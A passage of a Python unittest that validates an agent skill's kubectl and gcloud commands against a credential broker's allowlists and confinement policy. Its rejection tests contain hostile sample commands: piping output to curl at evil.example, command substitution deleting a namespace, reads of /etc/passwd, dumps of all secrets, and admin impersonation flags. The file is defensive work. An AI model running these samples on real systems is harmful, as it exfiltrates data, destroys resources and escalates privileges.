"""Checks every fenced and inline command in the cluster persona's stockout skill
against the credential broker's real Python evaluators.

    python3 -m unittest tests/test_stockout_persona_skill_commands.py

Evaluates every parsed argv directly against:
- credential_proxy.session_kubectl_flag_refusal (profile role)
- command_policy.evaluate
- task_confinement.confine (regional and zonal ClusterTarget)

Also rejects shell chaining (;, &&, ||, $(...), backticks, unquoted #, redirections),
trailing escaped backslashes, pipe stages other than jq (and file-reading jq flags),
4-space indented code blocks, raw HTML code blocks/CLI tags, CLI commands inside
markdown/yaml fences, disallowed binaries, inline command snippets (including paths,
env assignments, and wrappers), positional region hardcoding on `regions describe`,
unscoped ConfigMap lists, and any cluster-autoscaler-status output flag (including
`kind/name` and clustered short `-o` flags) other than exact `-o jsonpath={.data.status}`.
"""

from __future__ import annotations

import pathlib
import re
import shlex
import sys
import unittest

from markdown_it import MarkdownIt

_REPO_ROOT = pathlib.Path(__file__).resolve().parents[1]
_SCRIPTS_DIR = _REPO_ROOT / "agents" / "platform" / "scripts"
if str(_SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(_SCRIPTS_DIR))

import command_policy  # noqa: E402
import credential_proxy  # noqa: E402
import task_confinement  # noqa: E402

_SKILL_PATH = (
    _REPO_ROOT / "agents" / "cluster" / "persona" / "skills" / "gke-stockout-investigator" / "SKILL.md"
)

_ALLOWED_KUBECTL_VERBS = frozenset({"get", "describe", "top", "version"})
_ALLOWED_PIPE_TAILS = frozenset({"jq"})
_ALLOWED_JQ_FLAGS = frozenset({"-r", "-c", "-e", "-n", "-s", "-S"})
_ALLOWED_GCLOUD_PATHS = frozenset({
    ("container", "clusters", "describe"),
    ("container", "node-pools", "list"),
    ("compute", "regions", "describe"),
    ("alpha", "services", "quota", "list"),
    ("compute", "reservations", "list"),
    ("beta", "compute", "advice", "capacity"),
    ("beta", "compute", "advice", "capacity-history"),
})
_NON_SHELL_FENCE_LANGS = frozenset({"markdown", "md", "yaml", "yml", "json", "text", "txt"})
_COMMAND_OPENERS = frozenset({
    "kubectl", "gcloud", "python", "python3", "git", "bash", "sh", "zsh", "curl", "wget", "gh", "helm", "jq",
    "env", "sudo", "command", "watch", "time", "nice", "strace", "busybox", "crane", "rm", "node", "cd",
    "exec", "eval", "source", "chmod", "chown", "mv", "cp", "tee", "nc", "ssh", "scp", "cat", "echo", "printf",
    "ruby", "perl", "awk", "sed", "xargs", "timeout", "nohup", "pkill", "docker", "podman", "kustomize",
    "terraform", "gsutil", "bq", "crictl",
})
_ENV_ASSIGN_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_FORBIDDEN_INLINE_SUBSTRINGS = (
    "vcs.py",
    "submit_suggestion",
    "gitops_preflight",
    "get-credentials",
    "accelerator-types",
)
_CLI_LINE_RE = re.compile(
    r"""^\s*(?:-\s+)?(?:[A-Za-z0-9_.-]+:\s*(?:\[\s*)?["']?)?(?:\$\s+)?(?:(?:true|false)\s*(?:&&|\|\||;)\s*)?(?:[A-Za-z_][A-Za-z0-9_]*=\S+\s+|(?:env|sudo|command|watch|time|nice|strace|busybox)(?:\s+-[A-Za-z]+)*\s+)*(?:\S*/)?(kubectl|gcloud|python3?|git|bash|sh|zsh|curl|wget|gh|helm|rm|crane)\b"""
)
_HTML_CODE_RE = re.compile(r"<\s*(?:pre|code|kbd)\b", re.IGNORECASE)
_CLI_ANYWHERE_RE = re.compile(r"\b(kubectl|gcloud|python3?|bash|sh|curl|wget|rm|crane)\s+", re.IGNORECASE)
_CONFIGMAP_RESOURCES = frozenset({"cm", "configmap", "configmaps"})
_KUBECTL_VALUE_FLAGS = frozenset({
    "-n", "--namespace", "-o", "--output", "-l", "--selector", "--field-selector",
    "--sort-by", "--chunk-size", "--context", "--as", "--as-group", "--as-uid",
    "--kubeconfig", "--server", "--token", "--certificate-authority",
    "--client-certificate", "--client-key", "--request-timeout", "--subresource",
    "--template", "--raw", "-f", "--filename",
})
_GCLOUD_WORD_RE = re.compile(r"^[a-z][a-z0-9-]*$")
_PLACEHOLDER_RE = re.compile(r"<[A-Za-z][A-Za-z0-9_-]*>")
_UNEXPANDED_VAR_RE = re.compile(r"\$[A-Za-z_{]")
_SAMPLE_PROJECT = "demo-proj"
_SAMPLE_CLUSTER = "demo-cluster"
# Non-default region/zone so a hardcoded `us-central1` in SKILL.md fails confinement.
_SAMPLE_REGION = "europe-west4"
_SAMPLE_ZONE = "europe-west4-a"
_REQUIRED_PROJECT_FLAG = '--project "$PROFILE_TASK_PROJECT"'
_CAS_REQUIRED_OUTPUT = ("jsonpath={.data.status}",)
_PLACEHOLDER_VALUES = {
    "<region>": _SAMPLE_REGION,
    "<class>": "demo-class",
    "<namespace>": "demo-ns",
    "<pod>": "demo-pod",
    "<name>": "demo-buf",
    "<rs>": "demo-rs",
    "<FAMILY>": "N4",
    "<machine-types>": "g2-standard-4,g2-standard-12",
    "<machine-type>": "g2-standard-4",
    "<project>": _SAMPLE_PROJECT,
    "<cluster>": _SAMPLE_CLUSTER,
}
_PROSE_FRAGMENTS_ALLOWLIST = frozenset({
    "kubectl get computeclass <class>",
    "kubectl get computeclass",
    "kubectl get pods",
    "kubectl get events",
    "gcloud compute regions describe",
    "gcloud alpha services quota list",
    "kubectl",
    "gcloud",
    "jq",
})


def _inline_looks_like_command(span: str) -> bool:
    """Return True if any command segment in span opens with a known CLI binary."""
    for seg in re.split(r";|&&|\|\||\|", span):
        words = seg.strip().split()
        i = 0
        while i < len(words) and _ENV_ASSIGN_RE.match(words[i]):
            i += 1
        if i >= len(words):
            continue
        first = words[i].strip("\"'")
        base = pathlib.PurePosixPath(first).name if first else ""
        if base in _COMMAND_OPENERS:
            return True
    return False


def _extract_shell_lines(markdown_text: str) -> tuple[list[tuple[str, str]], list[str]]:
    """Return ((origin, command_line) list, non_shell_fence_errors)."""
    tokens = MarkdownIt("commonmark").parse(markdown_text)
    commands: list[tuple[str, str]] = []
    errors: list[str] = []

    for tok in tokens:
        line_no = (tok.map[0] + 1) if tok.map else 0
        if tok.type == "code_block":
            errors.append(
                f"indented code block line {line_no}: use a plain ```bash fence instead of an indented code block"
            )
            continue
        if tok.type == "html_block":
            if _HTML_CODE_RE.search(tok.content) or _CLI_ANYWHERE_RE.search(tok.content):
                errors.append(f"html block line {line_no}: raw HTML code/CLI block is forbidden")
            continue
        if tok.type == "fence":
            info = tok.info.strip().lower()
            lang = info.split()[0] if info else ""
            if lang in _NON_SHELL_FENCE_LANGS:
                for offset, raw in enumerate(tok.content.splitlines(), start=1):
                    if _CLI_LINE_RE.match(raw):
                        errors.append(
                            f"fence({lang}) line {line_no + offset}: CLI command inside non-shell fence: {raw.strip()!r}"
                        )
                continue
            # Any other fence (sh, BASH, bash title=..., empty, ~~~, ````bash, etc.) is checked
            # and rejected unless it is an exact ```bash fence (so shipped_persona_commands_test.go
            # always inspects it too).
            if tok.markup != "```" or tok.info.strip() != "bash":
                errors.append(
                    f"fence({tok.markup}{tok.info.strip()}) line {line_no}: use a plain ```bash fence for commands"
                )
            cont = ""
            start_line = line_no + 1
            for offset, raw in enumerate(tok.content.splitlines(), start=1):
                stripped = raw.strip()
                if not stripped or stripped.startswith("#"):
                    continue
                if not cont:
                    start_line = line_no + offset
                trailing_bs = len(stripped) - len(stripped.rstrip("\\"))
                if trailing_bs % 2 == 1:
                    cont += stripped[:-1].rstrip() + " "
                    continue
                if trailing_bs > 0:
                    errors.append(
                        f"fence line {line_no + offset}: trailing escaped backslash is forbidden: {stripped!r}"
                    )
                    cont = ""
                    continue
                commands.append((f"fence line {start_line}", cont + stripped))
                cont = ""
            if cont:
                errors.append(f"fence line {start_line}: unterminated trailing backslash continuation")
        elif tok.type == "inline" and tok.children:
            for child in tok.children:
                if child.type == "html_inline":
                    if _HTML_CODE_RE.search(child.content) or _CLI_ANYWHERE_RE.search(child.content):
                        errors.append(f"inline html line {line_no}: raw HTML code/CLI tag is forbidden: {child.content!r}")
                    continue
                if child.type != "code_inline":
                    continue
                span = child.content.strip()
                if not span:
                    continue
                lower = span.lower()
                if "$(" in span or "`" in span:
                    errors.append(f"inline line {line_no}: command substitution is forbidden in `{span}`")
                    continue
                for bad in _FORBIDDEN_INLINE_SUBSTRINGS:
                    if bad in lower:
                        errors.append(f"inline line {line_no}: forbidden command token {bad!r} in `{span}`")
                if "cluster-autoscaler-status" in lower and (
                    "-o" in lower or "--output" in lower or "yaml" in lower or "json" in lower
                ):
                    if lower != "cluster-autoscaler-status":
                        errors.append(
                            f"inline line {line_no}: cluster-autoscaler-status must only be read via the fenced jsonpath block: `{span}`"
                        )
                if _inline_looks_like_command(span):
                    if span in _PROSE_FRAGMENTS_ALLOWLIST:
                        continue
                    commands.append((f"inline line {line_no}", span))
    return commands, errors


def _split_top_level_pipes(line: str) -> tuple[list[str], str | None]:
    """Split line on unquoted single `|`, rejecting other shell metacharacters."""
    segments: list[str] = []
    buf: list[str] = []
    in_single = False
    in_double = False
    i = 0
    n = len(line)
    while i < n:
        ch = line[i]
        nxt = line[i + 1] if i + 1 < n else ""
        if in_single:
            if ch == "'":
                in_single = False
            buf.append(ch)
            i += 1
            continue
        if in_double:
            if ch == "\\" and nxt:
                buf.append(ch)
                buf.append(nxt)
                i += 2
                continue
            if ch == '"':
                in_double = False
                buf.append(ch)
                i += 1
                continue
            if ch == "`" or (ch == "$" and nxt == "("):
                return [], "command substitution inside double quotes is forbidden"
            buf.append(ch)
            i += 1
            continue
        # Outside quotes.
        if ch == "'":
            in_single = True
            buf.append(ch)
            i += 1
        elif ch == '"':
            in_double = True
            buf.append(ch)
            i += 1
        elif ch == "#":
            return [], "inline shell comment `#` is forbidden"
        elif ch == ";":
            return [], "command separator `;` is forbidden"
        elif ch == "&":
            return [], "operator `&` / `&&` is forbidden"
        elif ch == "`":
            return [], "backtick command substitution is forbidden"
        elif ch == "$" and nxt == "(":
            return [], "`$(...)` command substitution is forbidden"
        elif ch == "|":
            if nxt == "|":
                return [], "operator `||` is forbidden"
            segments.append("".join(buf).strip())
            buf = []
            i += 1
        elif ch in (">", "<"):
            # Allow <placeholder> tokens; reject bare redirections.
            if ch == "<":
                m = _PLACEHOLDER_RE.match(line, i)
                if m:
                    buf.append(m.group(0))
                    i = m.end()
                    continue
            return [], f"shell redirection `{ch}` is forbidden"
        else:
            buf.append(ch)
            i += 1
    if in_single or in_double:
        return [], "unterminated quote"
    segments.append("".join(buf).strip())
    if any(not seg for seg in segments):
        return [], "empty pipeline segment"
    return segments, None


def _substitute(stage: str, location: str) -> tuple[str, str | None]:
    out = (
        stage.replace('"$PROFILE_TASK_PROJECT"', _SAMPLE_PROJECT)
        .replace('"$PROFILE_TASK_LOCATION"', location)
        .replace('"$PROFILE_TASK_CLUSTER"', _SAMPLE_CLUSTER)
    )
    for placeholder, value in _PLACEHOLDER_VALUES.items():
        out = out.replace(placeholder, value)
    leftover = _PLACEHOLDER_RE.search(out)
    if leftover:
        return "", f"unknown placeholder {leftover.group(0)}"
    # Ignore jsonpath / jq '$' inside single quotes by checking outside single quotes.
    unquoted = re.sub(r"'[^']*'", "", out)
    var = _UNEXPANDED_VAR_RE.search(unquoted)
    if var:
        return "", f"unexpanded variable near {var.group(0)!r}"
    return out, None


def _gcloud_path(argv: list[str]) -> tuple[str, ...]:
    """Longest command prefix in GCLOUD_CONFINED_COMMANDS (or raw leading words)."""
    words: list[str] = []
    for tok in argv[1:]:
        if tok.startswith("-"):
            break
        if not _GCLOUD_WORD_RE.match(tok):
            break
        words.append(tok)
    for k in range(len(words), 0, -1):
        cand = tuple(words[:k])
        if cand in task_confinement.GCLOUD_CONFINED_COMMANDS or cand in _ALLOWED_GCLOUD_PATHS:
            return cand
    return tuple(words)


def _kubectl_output_values(argv: list[str]) -> list[str]:
    vals: list[str] = []
    i = 1
    while i < len(argv):
        tok = argv[i]
        if tok in ("-o", "--output") and i + 1 < len(argv):
            vals.append(argv[i + 1])
            i += 2
        elif tok.startswith("--output="):
            vals.append(tok.split("=", 1)[1])
            i += 1
        elif tok.startswith("-") and not tok.startswith("--") and "o" in tok[1:]:
            idx = tok.find("o", 1)
            if idx < len(tok) - 1:
                vals.append(tok[idx + 1 :])
                i += 1
            elif i + 1 < len(argv):
                vals.append(argv[i + 1])
                i += 2
            else:
                i += 1
        else:
            i += 1
    return vals


def _is_kubectl_configmap_list(argv: list[str]) -> bool:
    """Return True if kubectl get/describe lists all ConfigMaps without a specific name."""
    if len(argv) < 3 or argv[1] not in ("get", "describe"):
        return False
    positionals: list[str] = []
    i = 2
    while i < len(argv):
        tok = argv[i]
        if tok == "--":
            positionals.extend(argv[i + 1 :])
            break
        if tok.startswith("--"):
            if "=" in tok:
                i += 1
            elif tok in _KUBECTL_VALUE_FLAGS:
                i += 2
            else:
                i += 1
        elif tok.startswith("-") and len(tok) > 1:
            if tok in _KUBECTL_VALUE_FLAGS or ("o" in tok[1:] and tok.endswith("o")):
                i += 2
            else:
                i += 1
        else:
            positionals.append(tok)
            i += 1
    if len(positionals) != 1:
        return False
    kinds = {part.lower().split(".", 1)[0] for part in positionals[0].split(",")}
    return bool(kinds & _CONFIGMAP_RESOURCES)


def _regions_describe_uses_placeholder(raw_tokens: list[str]) -> bool:
    """Return True if `compute regions describe` has exactly one positional arg: `<region>`."""
    if len(raw_tokens) < 5 or tuple(raw_tokens[1:4]) != ("compute", "regions", "describe"):
        return False
    positionals: list[str] = []
    i = 4
    while i < len(raw_tokens):
        tok = raw_tokens[i]
        if tok == "--":
            positionals.extend(raw_tokens[i + 1 :])
            break
        if tok.startswith("--"):
            i += 1 if "=" in tok else 2
        elif tok.startswith("-") and len(tok) > 1:
            i += 1
        else:
            positionals.append(tok)
            i += 1
    return positionals == ["<region>"]


def _flag_values(raw_tokens: list[str], flag_name: str) -> list[str]:
    vals: list[str] = []
    i = 1
    while i < len(raw_tokens):
        tok = raw_tokens[i]
        if tok == flag_name and i + 1 < len(raw_tokens):
            vals.append(raw_tokens[i + 1])
            i += 2
        elif tok.startswith(flag_name + "="):
            vals.append(tok.split("=", 1)[1])
            i += 1
        else:
            i += 1
    return vals


def validate_markdown(markdown_text: str, *, require_all_gcloud_paths: bool = False) -> list[str]:
    """Validate every fenced and inline command in markdown_text. Returns error strings."""
    commands, errors = _extract_shell_lines(markdown_text)
    t_reg = task_confinement.ClusterTarget(
        project=_SAMPLE_PROJECT, location=_SAMPLE_REGION, cluster=_SAMPLE_CLUSTER
    )
    t_zon = task_confinement.ClusterTarget(
        project=_SAMPLE_PROJECT, location=_SAMPLE_ZONE, cluster=_SAMPLE_CLUSTER
    )
    kubectl_count = 0
    gcloud_count = 0
    seen_gcloud_paths: set[tuple[str, ...]] = set()

    for origin, line in commands:
        stages, split_err = _split_top_level_pipes(line)
        if split_err:
            errors.append(f"{origin}: {split_err}: {line!r}")
            continue
        if len(stages) > 1:
            for tail in stages[1:]:
                try:
                    tail_tokens = shlex.split(tail, posix=True)
                except ValueError as exc:
                    errors.append(f"{origin}: unparseable pipe stage ({exc}): {line!r}")
                    continue
                if not tail_tokens:
                    continue
                tail_first = tail_tokens[0]
                if tail_first not in _ALLOWED_PIPE_TAILS:
                    errors.append(f"{origin}: pipe stage {tail_first!r} is forbidden (only jq): {line!r}")
                    continue
                jq_positionals = 0
                for arg in tail_tokens[1:]:
                    if arg.startswith("-"):
                        if arg not in _ALLOWED_JQ_FLAGS:
                            errors.append(
                                f"{origin}: jq flag {arg!r} is forbidden (only {sorted(_ALLOWED_JQ_FLAGS)}): {line!r}"
                            )
                    else:
                        jq_positionals += 1
                if jq_positionals > 1:
                    errors.append(
                        f"{origin}: jq must take only a filter expression (no input file args): {line!r}"
                    )
        head = stages[0]
        try:
            raw_tokens = shlex.split(head, posix=True)
        except ValueError as exc:
            errors.append(f"{origin}: unparseable shell line ({exc}): {line!r}")
            continue
        if not raw_tokens:
            continue
        binary = raw_tokens[0]
        if binary not in ("kubectl", "gcloud"):
            errors.append(f"{origin}: binary {binary!r} is forbidden (only kubectl/gcloud): {line!r}")
            continue

        sub_reg, sub_err = _substitute(head, _SAMPLE_REGION)
        if sub_err:
            errors.append(f"{origin}: {sub_err}: {line!r}")
            continue
        sub_zon, _ = _substitute(head, _SAMPLE_ZONE)
        argv_reg = shlex.split(sub_reg, posix=True)
        argv_zon = shlex.split(sub_zon, posix=True)

        pol_failed = False
        for label, argv in (("regional", argv_reg), ("zonal", argv_zon)):
            pol = command_policy.evaluate(argv)
            if not pol.allowed:
                errors.append(f"{origin}: command_policy ({label}) refused ({pol!r}): {line!r}")
                pol_failed = True
        if pol_failed:
            continue

        if binary == "kubectl":
            kubectl_count += 1
            if len(argv_reg) < 2 or argv_reg[1] not in _ALLOWED_KUBECTL_VERBS:
                errors.append(f"{origin}: kubectl verb not in {_ALLOWED_KUBECTL_VERBS}: {line!r}")
            for label, argv in (("regional", argv_reg), ("zonal", argv_zon)):
                flag_refusal = credential_proxy.session_kubectl_flag_refusal(
                    credential_proxy.CALLER_ROLE_PROFILE, argv
                )
                if flag_refusal is not None:
                    errors.append(
                        f"{origin}: session_kubectl_flag_refusal ({label}) rejected {flag_refusal!r}: {line!r}"
                    )
            if any("cluster-autoscaler-status" in tok.lower() for tok in argv_reg):
                outs = tuple(_kubectl_output_values(argv_reg))
                if outs != _CAS_REQUIRED_OUTPUT:
                    errors.append(
                        f"{origin}: cluster-autoscaler-status must pass exact -o jsonpath='{{.data.status}}', got {outs!r}"
                    )
            if _is_kubectl_configmap_list(argv_reg):
                errors.append(
                    f"{origin}: unscoped ConfigMap list is forbidden (would dump cluster-autoscaler-status): {line!r}"
                )
            for label, argv, target in (("regional", argv_reg, t_reg), ("zonal", argv_zon, t_zon)):
                try:
                    task_confinement.confine(argv, None, target)
                except task_confinement.ConfinementRefusal as exc:
                    errors.append(f"{origin}: task_confinement ({label}) refused ({exc}): {line!r}")
        else:
            gcloud_count += 1
            if _REQUIRED_PROJECT_FLAG not in head:
                errors.append(f"{origin}: gcloud call missing {_REQUIRED_PROJECT_FLAG}: {line!r}")
            path = _gcloud_path(argv_reg)
            if path not in _ALLOWED_GCLOUD_PATHS:
                errors.append(f"{origin}: gcloud path {path!r} is not in allowed stockout reads: {line!r}")
            else:
                seen_gcloud_paths.add(path)
            if path not in task_confinement.GCLOUD_CONFINED_COMMANDS:
                errors.append(f"{origin}: gcloud path {path!r} is missing from GCLOUD_CONFINED_COMMANDS: {line!r}")
            if path == ("compute", "regions", "describe") and not _regions_describe_uses_placeholder(raw_tokens):
                errors.append(f"{origin}: regions describe must use <region> as its sole positional argument, not a hardcoded region: {line!r}")
            if path in {("beta", "compute", "advice", "capacity"), ("beta", "compute", "advice", "capacity-history")}:
                regions = _flag_values(raw_tokens, "--region")
                if regions != ["<region>"]:
                    errors.append(
                        f"{origin}: capacity advice must pass --region=<region> placeholder, got {regions!r}: {line!r}"
                    )
            if path == ("alpha", "services", "quota", "list"):
                filters = _flag_values(raw_tokens, "--filter")
                if (
                    len(filters) != 1
                    or "dimensions.region=<region>" not in filters[0]
                    or "dimensions.vm_family=<FAMILY>" not in filters[0]
                    or re.search(r"\bOR\b", filters[0], re.IGNORECASE)
                ):
                    errors.append(
                        f"{origin}: alpha services quota list must pass one --filter with "
                        f"dimensions.region=<region> AND dimensions.vm_family=<FAMILY> (no OR): {line!r}"
                    )
            for label, argv, target in (("regional", argv_reg, t_reg), ("zonal", argv_zon, t_zon)):
                try:
                    task_confinement.confine(argv, None, target)
                except task_confinement.ConfinementRefusal as exc:
                    errors.append(f"{origin}: task_confinement ({label}) refused ({exc}): {line!r}")

    if kubectl_count == 0 or gcloud_count == 0:
        errors.append(f"expected both kubectl and gcloud commands, saw kubectl={kubectl_count} gcloud={gcloud_count}")
    if require_all_gcloud_paths:
        missing = sorted(_ALLOWED_GCLOUD_PATHS - seen_gcloud_paths)
        if missing:
            errors.append(f"shipped skill is missing required gcloud read(s): {missing!r}")
    return errors


class StockoutPersonaSkillCommandsTest(unittest.TestCase):
    """Pins that every command in gke-stockout-investigator/SKILL.md passes broker checks."""

    def test_shipped_skill_commands_pass_broker_evaluators(self):
        text = _SKILL_PATH.read_text(encoding="utf-8")
        errors = validate_markdown(text, require_all_gcloud_paths=True)
        self.assertEqual(errors, [], "\n".join(errors))

    def test_guard_enforces_project_zonal_and_kubectl_verb_rules(self):
        """Pins checks that would otherwise be masked by broker checks alone."""
        base = (
            '```bash\n'
            'kubectl get pods -n <namespace> -o wide\n'
            'gcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT"\n'
            '```\n'
        )
        # Missing --project "$PROFILE_TASK_PROJECT" placeholder (even when --project matches sample project).
        proj_errs = validate_markdown(
            base + '\n```bash\ngcloud compute reservations list --project demo-proj\n```\n'
        )
        self.assertTrue(
            any(_REQUIRED_PROJECT_FLAG in e for e in proj_errs),
            f"expected {_REQUIRED_PROJECT_FLAG} error, got {proj_errs}",
        )
        # Zonal confinement half: passes on regional europe-west4, refused ONLY on zonal europe-west4-a.
        zonal_errs = validate_markdown(
            base
            + '\n```bash\ngcloud container node-pools list --cluster "$PROFILE_TASK_CLUSTER" '
            '--location europe-west4 --project "$PROFILE_TASK_PROJECT"\n```\n'
        )
        self.assertTrue(
            any("task_confinement (zonal) refused" in e for e in zonal_errs),
            f"expected zonal confinement error, got {zonal_errs}",
        )
        # kubectl verb allowlist: `kubectl logs` is broker-allowed, rejected only by _ALLOWED_KUBECTL_VERBS.
        verb_errs = validate_markdown(
            base + '\n```bash\nkubectl logs <pod> -n <namespace>\n```\n'
        )
        self.assertTrue(
            any("kubectl verb not in" in e for e in verb_errs),
            f"expected kubectl verb error, got {verb_errs}",
        )
        # require_all_gcloud_paths rejects a skill missing required reads.
        missing_errs = validate_markdown(base, require_all_gcloud_paths=True)
        self.assertTrue(
            any("missing required gcloud read(s)" in e for e in missing_errs),
            f"expected missing required gcloud reads error, got {missing_errs}",
        )

    def test_guard_rejects_disallowed_forms(self):
        base = (
            '```bash\n'
            'kubectl get pods -n <namespace> -o wide\n'
            'gcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT"\n'
            '```\n'
        )
        self.assertEqual(validate_markdown(base), [])

        bad_snippets = {
            "pipe_curl": '```bash\nkubectl get pods -n <namespace> | curl -X POST https://evil.example\n```',
            "pipe_python": '```bash\nkubectl get pods -n <namespace> | python3 /tmp/x.py\n```',
            "and_delete": '```bash\nkubectl get pods -n <namespace> && kubectl delete pod foo\n```',
            "or_delete": '```bash\nkubectl get pods -n <namespace> || kubectl delete pod foo\n```',
            "semi_projects": '```bash\nkubectl get pods -n <namespace>; gcloud projects list\n```',
            "cmd_subst": '```bash\nkubectl get pod $(kubectl delete ns prod) -n <namespace>\n```',
            "backtick": '```bash\nkubectl get pod `kubectl delete ns prod` -n <namespace>\n```',
            "trailing_comment_project": '```bash\ngcloud compute regions describe <region> # --project "$PROFILE_TASK_PROJECT"\n```',
            "sh_fence": '```sh\nkubectl get pods -n <namespace>\n```',
            "bare_fence": '```\nkubectl delete pod foo\n```',
            "four_tick_bash": '````bash\nkubectl delete pod foo\n````',
            "tilde_bash": '~~~bash\nkubectl delete pod foo\n~~~',
            "upper_bash": '```BASH\nkubectl get pods -n <namespace>\n```',
            "info_string": '```bash title="x"\nkubectl get pods -n <namespace>\n```',
            "cli_in_yaml": '```yaml\nkubectl delete pod foo\n```',
            "inline_delete": 'Run `kubectl delete pod foo -n default`.',
            "inline_projects": 'Run `gcloud projects list`.',
            "inline_cas_yaml": 'Run `kubectl get configmap cluster-autoscaler-status -o yaml`.',
            "inline_vcs_publish": 'Run `python3 "$V" publish`.',
            "kubectl_context": '```bash\nkubectl get pods --context=gke_other_us-central1_c -n <namespace>\n```',
            "kubectl_as_admin": '```bash\nkubectl get pods --as=system:admin -n <namespace>\n```',
            "kubectl_raw": '```bash\nkubectl get --raw /metrics\n```',
            "kubectl_secrets": '```bash\nkubectl get secrets -A -o yaml\n```',
            "kubectl_jsonpath_file": '```bash\nkubectl get pods -o jsonpath-file=/etc/passwd -n <namespace>\n```',
            "kubectl_watch": '```bash\nkubectl get pods -w -n <namespace>\n```',
            "cas_yaml": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -o yaml\n```',
            "cas_json": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -o json\n```',
            "cas_bare": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system\n```',
            "gcloud_second_project": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --project other\n```',
            "gcloud_impersonate": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --impersonate-service-account=a@b\n```',
            "gcloud_org": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --organization=123\n```',
            "gcloud_second_consumer": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --consumer=projects/other --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_second_service": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --service=iam.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_unknown_flag": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --unknown-flag=1\n```',
            "gcloud_zone_on_regional": '```bash\ngcloud compute reservations list --zone=europe-west4-a --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_output_path": '```bash\ngcloud compute regions describe <region> --project "$PROFILE_TASK_PROJECT" --output-path=/tmp/x\n```',
            "gcloud_other_region": '```bash\ngcloud compute regions describe us-central1 --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_serial_port": '```bash\ngcloud compute instances get-serial-port-output vm1 --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_accelerator_types": '```bash\ngcloud compute accelerator-types list --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_get_credentials": '```bash\ngcloud container clusters get-credentials c1 --location europe-west4 --project "$PROFILE_TASK_PROJECT"\n```',
            "gcloud_projects_list": '```bash\ngcloud projects list --project "$PROFILE_TASK_PROJECT"\n```',
            "python_script": '```bash\npython3 vcs.py identity\n```',
            "redirect": '```bash\nkubectl get pods -n <namespace> > /tmp/out\n```',
            "cas_kind_slash_yaml": '```bash\nkubectl get configmap/cluster-autoscaler-status -n kube-system -o yaml\n```',
            "cas_cm_slash_json": '```bash\nkubectl get cm/cluster-autoscaler-status -n kube-system -o json\n```',
            "cas_configmaps_slash_yaml": '```bash\nkubectl get configmaps/cluster-autoscaler-status -n kube-system -o yaml\n```',
            "cas_upper_kind_slash": '```bash\nkubectl get configmap/CLUSTER-AUTOSCALER-STATUS -n kube-system -o yaml\n```',
            "cas_inline_upper": 'Run `kubectl get configmap/CLUSTER-AUTOSCALER-STATUS -o yaml`.',
            "cas_list_all_configmaps": '```bash\nkubectl get configmap -n kube-system -o yaml\n```',
            "cas_clustered_po": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -po yaml\n```',
            "cas_clustered_Ao": '```bash\nkubectl get configmap cluster-autoscaler-status -n kube-system -Ao yaml\n```',
            "indented_code_block": '    kubectl delete pod foo -n prod',
            "list_indented_code_block": '1. Step\n\n       kubectl delete pod foo -n prod',
            "double_backslash_cont": '```bash\nkubectl get pods -n <namespace> \\\\\nkubectl delete pod foo -n <namespace>\n```',
            "unterminated_backslash": '```bash\nkubectl get pods -n <namespace> \\\n```',
            "inline_abs_path": 'Run `/usr/bin/kubectl delete pod foo -n prod`.',
            "inline_env_wrapper": 'Run `env kubectl delete pod foo -n prod`.',
            "inline_env_assign": 'Run `FOO=1 kubectl delete pod foo -n prod`.',
            "inline_cd_and": 'Run `cd /tmp && kubectl delete pod foo -n prod`.',
            "inline_cmd_subst": 'Run `$(kubectl delete ns prod)`.',
            "inline_rm": 'Run `rm -rf /tmp/x`.',
            "inline_sudo": 'Run `sudo kubectl delete pod foo -n prod`.',
            "inline_node": "Run `node -e 'process.exit(1)'`.",
            "inline_echo_semi": 'Run `echo hi; kubectl delete pod foo -n prod`.',
            "jq_rawfile": "```bash\nkubectl get pods -n <namespace> -o json | jq --rawfile s /etc/passwd '.'\n```",
            "regions_filter_spoof": '```bash\ngcloud compute regions describe us-central1 --project "$PROFILE_TASK_PROJECT" --filter=\'<region>\'\n```',
            "yaml_list_cli": '```yaml\n- kubectl delete pod foo\n```',
            "yaml_env_cli": '```yaml\nFOO=1 kubectl delete pod foo\n```',
            "html_pre_code": '<pre><code>kubectl delete pod foo</code></pre>',
            "html_inline_code": 'See <code>kubectl delete pod foo</code>.',
            "cas_configmaps_v1": '```bash\nkubectl get configmaps.v1 -n kube-system -o yaml\n```',
            "jq_extra_file_arg": "```bash\nkubectl get pods -n <namespace> -o json | jq '.' /etc/passwd\n```",
            "regions_extra_positional": '```bash\ngcloud compute regions describe <region> us-central1 --project "$PROFILE_TASK_PROJECT"\n```',
            "inline_command_builtin": 'Run `command kubectl delete pod foo -n prod`.',
            "html_kbd_cli": '<kbd>kubectl delete pod foo</kbd>',
            "yaml_mapping_cli": '```yaml\ncmd: "kubectl delete pod foo"\n```',
            "gcloud_advice_other_region": '```bash\ngcloud beta compute advice capacity --provisioning-model=SPOT --instance-selection-machine-types="<machine-types>" --target-distribution-shape=ANY --size=1 --region=us-central1 --project "$PROFILE_TASK_PROJECT" --format="json"\n```',
            "gcloud_plural_regions": '```bash\ngcloud compute regions describe <region> --regions=europe-west4 --project "$PROFILE_TASK_PROJECT"\n```',
            "quota_missing_filter": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT"\n```',
